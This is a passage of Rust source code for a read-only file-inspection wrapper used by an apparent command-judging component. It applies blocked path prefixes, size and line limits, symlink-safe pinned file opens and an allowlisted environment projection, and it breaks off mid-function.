use async_trait::async_trait;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::{Display, Formatter};
use std::path::{Path, PathBuf};

mod environment;
pub mod file_facts;
mod git_status;
pub use git_status::GIT_INSPECTION_TIMED_OUT;
mod opened_path;

const MAX_FILE_LINES: usize = 800;
const MAX_FILE_BYTES: usize = 32 * 1024;
const MAX_DIRECTORY_ENTRIES: usize = 100;

/// Server-enforced ceiling for one `read_file` payload (leaves ample room
/// inside a 512 KiB JSON message envelope even after escaping).
pub const MAX_REMOTE_FILE_BYTES: usize = 256 * 1024;
/// Server-enforced ceiling for explicit `max_lines` on remote `read_file` RPCs.
pub const MAX_REMOTE_FILE_LINES: usize = 10_000;

/// Line and byte bounds for a single wrapper file inspection read, derived from
/// the operator's UI settings (`judge.script_inspection_lines` and
/// `judge.context_token_budget`). `max_lines: None` means no line cap (bounded
/// only by `max_bytes`) for local reads; remote reads always clamp fail-closed.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub struct FileReadBounds {
    pub max_lines: Option<usize>,
    pub max_bytes: usize,
}

impl FileReadBounds {
    /// Default 800-line / 32 KiB bounds used when a caller or older remote
    /// dialer does not specify UI-derived bounds.
    pub const DEFAULT: Self = Self {
        max_lines: Some(MAX_FILE_LINES),
        max_bytes: MAX_FILE_BYTES,
    };

    /// Clamp byte and line limits fail-closed for remote peer RPCs: omitted or
    /// zero `max_lines` fall back to [`Self::DEFAULT`], never unlimited (Bug 9).
    pub fn clamped_remote(self) -> Self {
        let max_lines = match self.max_lines {
            Some(lines) if lines > 0 => Some(lines.min(MAX_REMOTE_FILE_LINES)),
            _ => Self::DEFAULT.max_lines,
        };
        Self {
            max_lines,
            max_bytes: self.max_bytes.clamp(1, MAX_REMOTE_FILE_BYTES),
        }
    }

    /// Tighten `self` so it never exceeds `limit` in either lines or bytes.
    /// Zero `max_lines` fails closed to [`Self::DEFAULT`] rather than unlimited (Bug 9).
    pub fn clamp_to(self, limit: Self) -> Self {
        let norm = |opt: Option<usize>| match opt {
            Some(0) => Self::DEFAULT.max_lines,
            other => other,
        };
        let max_lines = match (norm(self.max_lines), norm(limit.max_lines)) {
            (Some(a), Some(b)) => Some(a.min(b)),
            (Some(a), None) => Some(a),
            (None, Some(b)) => Some(b),
            (None, None) => None,
        };
        Self {
            max_lines,
            max_bytes: self.max_bytes.min(limit.max_bytes).max(1),
        }
    }
}

/// Open a canonical local path component-by-component without following
/// symlinks/reparse points or blocking on FIFOs/devices, verifying post-open
/// handle type (`is_file()` / `is_dir()`) (Bugs 5, 6, 7).
pub fn open_pinned(canonical: &Path, directory: bool) -> std::io::Result<std::fs::File> {
    opened_path::open(canonical, directory)
}

/// Read an already-opened regular file handle using bounded line/byte caps
/// without reopening any pathname (Bug 5).
pub fn read_opened_file_bounded(
    file: std::fs::File,
    bounds: FileReadBounds,
) -> std::io::Result<JudgeToolResponse> {
    if !file.metadata()?.is_file() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "opened handle is not a regular file",
        ));
    }
    capped_opened_file_with(file, bounds)
}

/// Read an already-opened regular file handle whole up to `max_bytes` without
/// reopening any pathname (Bug 5).
pub fn read_opened_file_whole(
    file: std::fs::File,
    max_bytes: usize,
) -> std::io::Result<JudgeToolResponse> {
    if !file.metadata()?.is_file() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            "opened handle is not a regular file",
        ));
    }
    whole_opened_file(file, max_bytes)
}

/// Enumerate directory entry names from an already-opened directory handle
/// without reopening any pathname (Bug 5).
pub fn read_opened_directory_names(
    file: std::fs::File,
    canonical: &Path,
) -> std::io::Result<Vec<String>> {
    opened_path::directory_names(file, canonical, MAX_DIRECTORY_ENTRIES)
}

impl Default for FileReadBounds {
    fn default() -> Self {
        Self::DEFAULT
    }
}

#[cfg(all(test, unix))]
#[path = "file_inspect_race_tests.rs"]
mod race_tests;

#[cfg(test)]
#[path = "file_inspect_canonical_tests.rs"]
mod canonical_tests;

#[cfg(all(test, any(target_os = "macos", target_os = "linux")))]
#[path = "file_inspect_deny_case_tests.rs"]
mod deny_case_tests;

#[cfg(all(test, unix))]
#[derive(Debug)]
struct ReadPathGate {
    checked: std::sync::mpsc::SyncSender<()>,
    resume: std::sync::Mutex<std::sync::mpsc::Receiver<()>>,
}

#[cfg(all(test, unix))]
impl ReadPathGate {
    fn wait(&self) {
        self.checked.send(()).expect("race fixture observer");
        self.resume
            .lock()
            .unwrap()
            .recv_timeout(std::time::Duration::from_secs(5))
            .expect("bounded race fixture release");
    }
}

/// Read-only judge tool request surface supported by the wrapper.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum JudgeToolRequest {
    ReadFile { path: String },
    ListDirectory { path: String },
}

impl JudgeToolRequest {
    /// Return the file-system path carried by this read-only request.
    pub fn path(&self) -> &str {
        match self {
            Self::ReadFile { path } | Self::ListDirectory { path } => path,
        }
    }
}

/// Text response returned by file-inspection and context-listing RPCs.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct JudgeToolResponse {
    pub content: String,
    /// Whether a file read hit its byte or line limit. `None` is a
    /// listing, or a reply from an older or remote `mw-wrapper` without the
    /// field: completeness unknown, never "complete" (U12, W-10).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub truncated: Option<bool>,
    /// A file read: the file's full size in bytes, when known.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub total_bytes: Option<u64>,
    /// Source bytes kept before any proxy-side redaction overlay lengthened a
    /// truncated read (review #24499 (a)). Proxy-local; never serialized.
    #[serde(skip)]
    pub source_shown_bytes: Option<usize>,
    /// For an uncut local read (`truncated == Some(false)`), whether the raw
    /// bytes on disk ended with `\n` before line-join normalization stripped it
    /// (review #25403: exact seam when displaying a single literal append).
    /// Proxy-local; never serialized.
    #[serde(skip)]
    pub ends_with_newline: Option<bool>,
}

impl JudgeToolResponse {
    /// A listing or other text reply that isn't a file read.
    pub fn text(content: impl Into<String>) -> Self {
        Self {
            content: content.into(),
            ..Self::default()
        }
    }

    /// A file read: the text shown, whether the cap cut it, and its size.
    pub fn file(content: String, truncated: bool, total_bytes: Option<u64>) -> Self {
        Self {
            content,
            truncated: Some(truncated),
            total_bytes,
            source_shown_bytes: None,
            ends_with_newline: None,
        }
    }
}

/// Allowlisted environment context. The wrapper projects both RPC directions;
/// callers may apply additional configured redaction before prompts or logs.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct EnvVarsResponse {
    #[serde(
        serialize_with = "serialize_environment",
        deserialize_with = "deserialize_environment"
    )]
    vars: Vec<(String, String)>,
}

impl EnvVarsResponse {
    /// Construct a response that satisfies the wrapper environment contract.
    pub fn projected(vars: impl IntoIterator<Item = (String, String)>) -> Self {
        Self {
            vars: environment::project(vars),
        }
    }

    /// Borrow the projected environment pairs without exposing a mutable escape hatch.
    pub fn as_pairs(&self) -> &[(String, String)] {
        &self.vars
    }

    /// Consume the response and return its already-projected environment pairs.
    pub fn into_pairs(self) -> Vec<(String, String)> {
        self.vars
    }
}

fn serialize_environment<S>(vars: &[(String, String)], serializer: S) -> Result<S::Ok, S::Error>
where
    S: serde::Serializer,
{
    environment::project(vars.iter().cloned()).serialize(serializer)
}

fn deserialize_environment<'de, D>(deserializer: D) -> Result<Vec<(String, String)>, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let vars = Vec::<(String, String)>::deserialize(deserializer)?;
    Ok(environment::project(vars))
}

/// Public wrapper configuration used by local and remote transports.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WrapperConfig {
    pub workspace_root: Option<PathBuf>,
    pub blocked_prefixes: Vec<String>,
}

impl Default for WrapperConfig {
    fn default() -> Self {
        Self {
            workspace_root: None,
            blocked_prefixes: default_blocked_prefixes(),
        }
    }
}

impl WrapperConfig {
    /// Build a wrapper config rooted at a workspace directory.
    pub fn for_workspace(workspace_root: impl Into<PathBuf>) -> Self {
        Self {
            workspace_root: Some(workspace_root.into()),
            ..Self::default()
        }
    }

    /// Replace the blocked-prefix policy. Use an empty vec only for explicit allow-all tests.
    pub fn with_blocked_prefixes(mut self, blocked_prefixes: Vec<String>) -> Self {
        self.blocked_prefixes = blocked_prefixes;
        self
    }

    /// Use judge-config prefixes when supplied, otherwise keep the wrapper defaults.
    pub fn from_judge_blocked_prefixes(blocked_prefixes: &[String]) -> Self {
        if blocked_prefixes.is_empty() {
            Self::default()
        } else {
            Self::default().with_blocked_prefixes(blocked_prefixes.to_vec())
        }
    }
}

/// Access failures are deliberately generic about transport internals and file contents.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WrapperAccessError {
    BlockedPrefix {
        path: String,
        prefix: String,
    },
    Transport(String),
    /// A local file-system access failed. The [`std::io::ErrorKind`] is kept
    /// so a caller can name the cause (missing, denied, not a file) without
    /// parsing the message; `message` is the text these failures carried as
    /// `Transport` before this variant existed, so operator-visible output is
    /// unchanged.
    Io {
        kind: std::io::ErrorKind,
        message: String,
    },
    /// Round 3, A (review #15383 finding 2): the judge file guard's note that a
    /// named file outside the root is not read ahead but readable on request.
    /// Only the guard makes it, and it never crosses a transport, so no file
    /// name, refusal text or peer can pose as it.
    ReadableOnRequest(String),
}

impl WrapperAccessError {
    /// A local file-system failure, keeping the kind and the step's wording.
    pub fn io(step: &str, error: std::io::Error) -> Self {
        Self::Io {
            kind: error.kind(),
            message: format!("{step}: {error}"),
        }
    }

    /// The [`std::io::ErrorKind`] a local file-system access failed with, when
    /// the wrapper kept it. Errors that crossed a transport boundary carry
    /// none.
    pub fn io_kind(&self) -> Option<std::io::ErrorKind> {
        match self {
            Self::Io { kind, .. } => Some(*kind),
            Self::BlockedPrefix { .. } | Self::Transport(_) | Self::ReadableOnRequest(_) => None,
        }
    }
}

impl Display for WrapperAccessError {
    fn fmt(&self, formatter: &mut Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::BlockedPrefix { path, prefix } => {
                write!(formatter, "path {path} is blocked by prefix {prefix}")
            }
            Self::Transport(message)
            | Self::Io { message, .. }
            | Self::ReadableOnRequest(message) => formatter.write_str(message),
        }
    }
}

impl std::error::Error for WrapperAccessError {}

/// Read-only wrapper RPC contract used by judge tools and context sinks.
#[async_trait]
pub trait WrapperClient: Send + Sync {
    /// Whether this wrapper reads another machine's files (a remote wrapper
    /// peer). Its paths then name files the proxy's own disk knows nothing
    /// about, so the judge file guard checks them as text only. Every local
    /// wrapper, and anything that does not say otherwise, is `false`.
    fn is_remote(&self) -> bool {
        false
    }

    /// Operating system reported by a remote peer during registration (`"linux"`,
    /// `"macos"`, `"windows"`), if known (Bug 8).
    fn peer_os(&self) -> Option<String> {
        None
    }

    /// Whether this client consumes capability-pinned local file handles
    /// directly via [`Self::read_opened_file_bounded`] and
    /// [`Self::list_opened_directory`] (Bug 5). Custom test mocks default to
    /// `false` so their injected read/list responses are preserved.
    fn supports_pinned_open(&self) -> bool {
        false
    }

    /// Whether this local wrapper serves in-memory test fixtures instead of the
    /// host filesystem (so capability-pinned direct FD opens fall back to the
    /// wrapper's in-memory store).
    fn has_in_memory_fixtures(&self) -> bool {
        false
    }

    /// Record a `(candidate_spelling, resolved_canonical)` alias observed when
    /// admitting a path so `ReadCache::first_changed_since_read` can detect a
    /// symlink or parent-directory swap between read and verdict.
    fn note_resolved_path_alias(&self, _candidate: &Path, _canonical: &Path) {}

    /// Policy only: preserve the original request and do not confer a cached
    /// grant. Unknown/generic/remote implementations retain raw-path policy.
    async fn preflight_judge_request(
        &self,
        request: &JudgeToolRequest,
        _workspace_hint: Option<&Path>,
        judge_blocked_prefixes: &[String],
    ) -> Result<(), WrapperAccessError> {
        enforce_not_blocked_async(request.path(), judge_blocked_prefixes).await
    }

    async fn read_file(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError>;
    /// [`Self::read_file`] honoring caller-supplied UI bounds (`max_lines`,
    /// `max_bytes`). Transports that do not override this fall back to
    /// [`Self::read_file`].
    async fn read_file_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file(path).await
    }
    /// [`Self::read_file`] for a named judge-context consumer, so an
    /// unavailable read is counted under its kind
    /// (`JudgeContextCounts::unavailable_by_cause`). The judge file guard
    /// records the kind; every other wrapper simply reads. The judge's own
    /// tools call [`Self::read_file`] and count as `tool`.
    async fn read_file_as(
        &self,
        _kind: mw_core::judge_observation::JudgeUnavailableKind,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file(path).await
    }
    /// Internal read of an already-authorized canonical spelling. Transports
    /// without an opened-object guarantee must not fall back to `read_file`.
    async fn read_file_canonical(
        &self,
        _path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "canonical file inspection is unavailable".into(),
        ))
    }
    /// [`Self::read_file_canonical`] honoring caller-supplied UI bounds.
    async fn read_file_canonical_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_canonical(path).await
    }
    /// Round 3, A (worker-1 Reviewer/Judge #15328, review #15329 (2)): a file the
    /// judged command executes, from the judge's per-call array, at an
    /// already-authorized canonical spelling, read whole up to `max_bytes`
    /// (no line cap) through the same guarded open as
    /// [`Self::read_file_canonical`]. For executed array entries only; the
    /// judge's own reads use the configured file inspection bounds. Transports
    /// without an opened-object guarantee have none, and the caller keeps
    /// its bounded read.
    async fn read_executed_file_canonical(
        &self,
        _path: &str,
        _max_bytes: usize,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "whole executed-file inspection is unavailable".into(),
        ))
    }
    /// The agent's own file in a shared temporary folder, at an
    /// already-authorized canonical spelling (judge-e2e §0a step 5): the same
    /// guarded open as [`Self::read_file_canonical`], and the opened file must
    /// be a regular file of this process's effective user with one link.
    /// Transports without that guarantee have none.
    async fn read_own_temp_file_canonical(
        &self,
        _path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "own temporary file inspection is unavailable".into(),
        ))
    }
    /// [`Self::read_own_temp_file_canonical`] honoring caller-supplied UI bounds.
    async fn read_own_temp_file_canonical_bounded(
        &self,
        path: &str,
        _bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_own_temp_file_canonical(path).await
    }
    /// Facts about an already-authorized canonical file the judge cannot be
    /// shown as text (judge-e2e §0a step 6): its kind, size, modification
    /// time, ownership flags and, for a recognised program only, its SHA-256.
    /// Never its content; never executed. Transports without an opened-object
    /// guarantee have none, and the caller keeps its `not_text` refusal.
    async fn file_facts_canonical(
        &self,
        _path: &str,
    ) -> Result<file_facts::FileFacts, WrapperAccessError> {
        Err(WrapperAccessError::Transport(
            "file facts are unavailable".into(),
        ))
    }
    /// Read directly from a capability-pinned `std::fs::File` handle opened by
    /// the guard after full policy verification, without re-canonicalizing or
    /// re-opening any pathname (Bug 5). Returns `None` for remote/mock/in-memory
    /// wrappers so the caller falls back to pathname RPC.
    async fn read_opened_file_bounded(
        &self,
        _canonical: &Path,
        _file: std::fs::File,
        _bounds: FileReadBounds,
    ) -> Option<Result<JudgeToolResponse, WrapperAccessError>> {
        None
    }

    /// List directly from a capability-pinned directory `std::fs::File` handle
    /// without re-canonicalizing or re-opening any pathname (Bug 5).
    async fn list_opened_directory(
        &self,
        _canonical: &Path,
        _file: std::fs::File,
    ) -> Option<Result<JudgeToolResponse, WrapperAccessError>> {
        None
    }

    async fn list_directory(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_workspace_listing(&self) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_git_status(&self) -> Result<JudgeToolResponse, WrapperAccessError>;
    async fn get_env_vars(&self) -> Result<EnvVarsResponse, WrapperAccessError>;
}

/// In-process wrapper for tests and local operation.
#[derive(Debug, Clone, Default)]
pub struct LoopbackWrapper {
    pub(crate) config: WrapperConfig,
    files: HashMap<String, String>,
    directories: HashMap<String, Vec<String>>,
    git_status: Option<String>,
    env_vars: BTreeMap<String, String>,
    #[cfg(all(test, unix))]
    read_path_gate: Option<std::sync::Arc<ReadPathGate>>,
    #[cfg(all(test, unix))]
    opened_path_gate: Option<std::sync::Arc<ReadPathGate>>,
}

impl LoopbackWrapper {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_config(config: WrapperConfig) -> Self {
        Self {
            config,
            ..Self::default()
        }
    }

    pub fn with_file(mut self, path: impl Into<String>, content: impl Into<String>) -> Self {
        self.files.insert(path.into(), content.into());
        self
    }

    pub fn with_directory(mut self, path: impl Into<String>, entries: Vec<String>) -> Self {
        self.directories.insert(path.into(), entries);
        self
    }

    pub fn with_git_status(mut self, status: impl Into<String>) -> Self {
        self.git_status = Some(status.into());
        self
    }

    pub fn with_env_vars(mut self, vars: BTreeMap<String, String>) -> Self {
        self.env_vars = vars;
        self
    }

    pub(crate) fn public_config(&self) -> WrapperConfig {
        self.config.clone()
    }

    fn filesystem_candidate_path(&self, requested: &Path) -> PathBuf {
        if requested.is_relative()
            && let Some(root) = &self.config.workspace_root
        {
            return root.join(requested);
        }
        requested.to_path_buf()
    }

    fn request_policy_path(&self, path: &str) -> PathBuf {
        #[cfg(windows)]
        if let Some(root) = &self.config.workspace_root
            && root.is_absolute()
            && let Some(root) = root.to_str()
            && windows_can_bind_workspace_relative(path, root)
        {
            return self.filesystem_candidate_path(Path::new(path));
        }
        PathBuf::from(path)
    }

    fn policy_candidate_path(&self, requested: &Path) -> Result<PathBuf, WrapperAccessError> {
        self.absolute_policy_path(self.filesystem_candidate_path(requested))
    }

    fn absolute_policy_path(&self, candidate: PathBuf) -> Result<PathBuf, WrapperAccessError> {
        if candidate.is_relative() && !self.config.blocked_prefixes.is_empty() {
            return std::env::current_dir()
                .map(|current_dir| current_dir.join(candidate))
                .map_err(|_| {
                    WrapperAccessError::Transport(
                        "cannot resolve relative path for blocked-prefix policy".into(),
                    )
                });
        }
        Ok(candidate)
    }

    async fn inspect_filesystem(
        &self,
        candidate: PathBuf,
        directory: bool,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.inspect_filesystem_with_bounds(candidate, directory, FileReadBounds::DEFAULT)
            .await
    }

    async fn inspect_filesystem_with_bounds(
        &self,
        candidate: PathBuf,
        directory: bool,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let gate = self.read_path_gate.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        tokio::task::spawn_blocking(move || {
            // All filesystem resolution, including policy preflight, belongs
            // on the blocking pool. Never round-trip paths through UTF-8.
            enforce_not_blocked_path(&candidate, &prefixes)?;
            let canonical = std::fs::canonicalize(&candidate)
                .map_err(|error| WrapperAccessError::io("path unavailable", error))?;
            enforce_not_blocked_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = gate {
                gate.wait();
            }
            let file = opened_path::open(&canonical, directory)
                .map_err(|error| WrapperAccessError::io("path open failed", error))?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            if directory {
                let names =
                    opened_path::directory_names(file, &canonical, MAX_DIRECTORY_ENTRIES)
                        .map_err(|error| WrapperAccessError::io("directory read failed", error))?;
                Ok(JudgeToolResponse::text(names.join("\n")))
            } else {
                if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                    return Err(WrapperAccessError::io(
                        "file read failed",
                        std::io::Error::new(
                            std::io::ErrorKind::InvalidInput,
                            "path is not a regular file",
                        ),
                    ));
                }
                capped_opened_file_with(file, bounds)
                    .map_err(|error| WrapperAccessError::io("file read failed", error))
            }
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    fn memory_file(&self, path: &str) -> Option<&String> {
        self.files
            .get(path)
            .or_else(|| self.files.get(&normalize_prefix(path)))
    }

    fn memory_directory(&self, path: &str) -> Option<Vec<String>> {
        self.directories
            .get(path)
            .cloned()
            .or_else(|| self.directories.get(&normalize_prefix(path)).cloned())
            .or_else(|| derive_directory_entries(path, &self.files))
    }
}

#[async_trait]
impl WrapperClient for LoopbackWrapper {
    fn supports_pinned_open(&self) -> bool {
        !self.has_in_memory_fixtures()
    }

    fn has_in_memory_fixtures(&self) -> bool {
        !self.files.is_empty() || !self.directories.is_empty()
    }
    #[cfg(windows)]
    async fn preflight_judge_request(
        &self,
        request: &JudgeToolRequest,
        workspace_hint: Option<&Path>,
        judge_blocked_prefixes: &[String],
    ) -> Result<(), WrapperAccessError> {
        let raw = request.path();
        if Path::new(raw).is_absolute() {
            // Existing absolute requests retain the old judge preflight;
            // normal inspection still enforces the wrapper's own policy.
            return enforce_not_blocked_async(raw, judge_blocked_prefixes).await;
        }
        let refused = |error| match judge_blocked_prefixes
            .first()
            .or(self.config.blocked_prefixes.first())
        {
            Some(prefix) => WrapperAccessError::BlockedPrefix {
                path: raw.to_string(),
                prefix: prefix.clone(),
            },
            None => error,
        };
        // A supplied hint is authoritative even if invalid. Never replace it
        // with the configured root, the process cwd or a per-drive cwd.
        let root = workspace_hint
            .or(self.config.workspace_root.as_deref())
            .ok_or_else(|| {
                refused(WrapperAccessError::Transport(
                    "judge workspace root is unknown".into(),
                ))
            })?;
        let root = root.to_path_buf();
        let original = raw.to_string();
        let observations = tokio::task::spawn_blocking(move || {
            windows_relative_path_observations(&original, &root)
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("path policy check failed: {error}"))
        })?
        .map_err(refused)?;
        for prefixes in [
            judge_blocked_prefixes,
            self.config.blocked_prefixes.as_slice(),
        ] {
            enforce_not_blocked_candidate_async(observations.paths()[0], prefixes).await?;
            enforce_windows_relative_ancestor_policy_async(raw, observations.paths()[0], prefixes)
                .await?;
        }
        Ok(())
    }

    async fn read_file(&self, path: &str) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_bounded(path, FileReadBounds::DEFAULT).await
    }

    async fn read_file_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        enforce_not_blocked_candidate_async(
            &self.request_policy_path(path),
            &self.config.blocked_prefixes,
        )
        .await?;
        let candidate = self.policy_candidate_path(Path::new(path))?;
        enforce_not_blocked_candidate_async(&candidate, &self.config.blocked_prefixes).await?;
        #[cfg(windows)]
        enforce_windows_relative_ancestor_policy_async(
            path,
            &candidate,
            &self.config.blocked_prefixes,
        )
        .await?;
        if let Some(content) = self.memory_file(path) {
            return Ok(capped_memory_file_with(content, bounds));
        }

        self.inspect_filesystem_with_bounds(
            self.filesystem_candidate_path(Path::new(path)),
            false,
            bounds,
        )
        .await
    }

    #[cfg(any(unix, windows))]
    async fn read_file_canonical(
        &self,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_file_canonical_bounded(path, FileReadBounds::DEFAULT)
            .await
    }

    #[cfg(any(unix, windows))]
    async fn read_file_canonical_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = PathBuf::from(path);
        if !canonical.is_absolute()
            || path.contains('\0')
            || canonical.components().any(|part| {
                matches!(
                    part,
                    std::path::Component::CurDir | std::path::Component::ParentDir
                )
            })
            || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str()
        {
            return Err(WrapperAccessError::Transport(
                "canonical file inspection requires an unambiguous absolute path".into(),
            ));
        }
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let gate = self.read_path_gate.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        tokio::task::spawn_blocking(move || {
            // The guard authorized this exact spelling. Re-resolving it could
            // follow a replacement link outside that grant. Resolve policy
            // prefixes only; never canonicalize the requested path again.
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = gate {
                gate.wait();
            }
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                return Err(WrapperAccessError::Transport(
                    "canonical file inspection requires a regular file".into(),
                ));
            }
            capped_opened_file_with(file, bounds).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// Round 3, A: the guarded open of `read_file_canonical` (no re-resolve,
    /// final component never followed, a regular file only, blocked prefixes
    /// on the exact spelling), read whole up to `max_bytes`.
    #[cfg(any(unix, windows))]
    async fn read_executed_file_canonical(
        &self,
        path: &str,
        max_bytes: usize,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = PathBuf::from(path);
        if !canonical.is_absolute()
            || path.contains('\0')
            || canonical.components().any(|part| {
                matches!(
                    part,
                    std::path::Component::CurDir | std::path::Component::ParentDir
                )
            })
            || canonical.components().collect::<PathBuf>().as_os_str() != canonical.as_os_str()
        {
            return Err(WrapperAccessError::Transport(
                "canonical file inspection requires an unambiguous absolute path".into(),
            ));
        }
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                return Err(WrapperAccessError::Transport(
                    "canonical file inspection requires a regular file".into(),
                ));
            }
            whole_opened_file(file, max_bytes).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// judge-e2e §0a step 5: the guarded open of `read_file_canonical` (no
    /// re-resolve, non-blocking, final component never followed), then the
    /// opened file itself must be this effective user's regular file with one
    /// link. Windows has no ownership model here yet (U29) and keeps the
    /// trait's "unavailable".
    #[cfg(unix)]
    async fn read_own_temp_file_canonical(
        &self,
        path: &str,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        self.read_own_temp_file_canonical_bounded(path, FileReadBounds::DEFAULT)
            .await
    }

    #[cfg(unix)]
    async fn read_own_temp_file_canonical_bounded(
        &self,
        path: &str,
        bounds: FileReadBounds,
    ) -> Result<JudgeToolResponse, WrapperAccessError> {
        let canonical = unambiguous_absolute(path).ok_or_else(|| {
            WrapperAccessError::Transport(
                "own temporary file inspection requires an unambiguous absolute path".into(),
            )
        })?;
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            let metadata = file.metadata().map_err(|error| {
                WrapperAccessError::Transport(format!("file metadata failed: {error}"))
            })?;
            own_file_check(&metadata, rustix::process::geteuid().as_raw())?;
            capped_opened_file_with(file, bounds).map_err(|error| {
                WrapperAccessError::Transport(format!("file read failed: {error}"))
            })
        })
        .await
        .map_err(|error| {
            WrapperAccessError::Transport(format!("file inspection failed: {error}"))
        })?
    }

    /// judge-e2e §0a step 6: the same guarded open as `read_file_canonical`
    /// (blocked prefixes, no re-resolve, a regular file), then facts from that
    /// open file. Windows ACL ownership is not modelled yet (13-14), so
    /// Windows keeps the trait's "unavailable".
    #[cfg(unix)]
    async fn file_facts_canonical(
        &self,
        path: &str,
    ) -> Result<file_facts::FileFacts, WrapperAccessError> {
        let canonical = unambiguous_absolute(path).ok_or_else(|| {
            WrapperAccessError::Transport("file facts require an unambiguous absolute path".into())
        })?;
        let prefixes = self.config.blocked_prefixes.clone();
        tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            let file = opened_path::open(&canonical, false).map_err(|error| {
                WrapperAccessError::Transport(format!("path open failed: {error}"))
            })?;
            file_facts::facts_from_open_file(&file, &canonical).map_err(|error| {
                WrapperAccessError::Transport(format!("file facts failed: {error}"))
            })
        })
        .await
        .map_err(|error| WrapperAccessError::Transport(format!("file facts failed: {error}")))?
    }

    async fn read_opened_file_bounded(
        &self,
        canonical: &Path,
        file: std::fs::File,
        bounds: FileReadBounds,
    ) -> Option<Result<JudgeToolResponse, WrapperAccessError>> {
        if self.has_in_memory_fixtures() {
            return None;
        }
        let canonical = canonical.to_path_buf();
        let prefixes = self.config.blocked_prefixes.clone();
        #[cfg(all(test, unix))]
        let opened_gate = self.opened_path_gate.clone();
        let result = tokio::task::spawn_blocking(move || {
            enforce_not_blocked_canonical_path(&canonical, &prefixes)?;
            #[cfg(all(test, unix))]
            if let Some(gate) = opened_gate {
                gate.wait();
            }
            if !file.metadata().is_ok_and(|metadata| metadata.is_file()) {
                return Err(WrapperAccessError::io(
                    "file read failed",
                    std::io::Error::new(
                        std::io::ErrorKind::InvalidInput,
                        "path is not a regular file",
                    ),
                ));
            }
            capped_opened_file_with(file, bounds)
                .map_err(|error| WrapperAccessError::io("file read failed", error))
        })
        .await
        .unwrap_or_else(|error| {
            Err(WrapperAccessError::Transport(format!(
                "file inspection failed: {error}"
